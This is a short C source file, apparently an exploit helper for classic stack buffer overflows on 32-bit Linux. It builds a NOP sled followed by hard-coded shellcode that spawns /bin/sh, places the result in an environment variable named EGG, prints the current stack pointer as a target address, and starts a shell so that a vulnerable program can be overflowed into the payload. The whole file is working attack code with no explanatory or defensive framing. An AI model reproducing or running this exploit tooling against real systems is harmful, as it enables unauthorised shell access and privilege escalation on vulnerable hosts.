#include <stdio.h>
#include <stdlib.h> 
#include <string.h> 
#include <unistd.h> 

#define BUFSIZE 1024    
#define NOP 0x90 

char shellcode[] = 
	"\xEB\x1E\x5E\x31\xC0\x88\x46\x07\x89\x76\x08\x89\x46\x0C\xB0\x0B"
	"\x89\xF3\x8D\x4E\x08\x31\xD2\xCD\x80\x31\xDB\x89\xD8\x40\xCD\x80"
	"\xE8\xDD\xFF\xFF\xFF\x2F\x62\x69\x6E\x2F\x73\x68";

unsigned long get_esp(void) { 
	__asm__("movl %esp,%eax"); 
} 

int main(int argc, char **argv) {
	char *ptr, *shellbuf; 
	long addr; 
	int  i;
	extern char **environ;

	shellbuf=malloc(BUFSIZE);  
	
	addr = get_esp();
	printf("Using address: 0x%lx\n", addr); 
	
	ptr = shellbuf; 
	for (i = 0; i < BUFSIZE - strlen(shellcode) - 1; i++) 
		*(ptr++) = NOP; 

	for (i = 0; i < strlen(shellcode); i++) 
		*(ptr++) = shellcode[i]; 

	shellbuf[BUFSIZE - 1] = '\0'; 

	memcpy(shellbuf,"EGG=",4); 
	putenv(shellbuf); 

	execle("/bin/sh", "sh", "-c", "/bin/bash", NULL, environ);
		
	return 0;
}
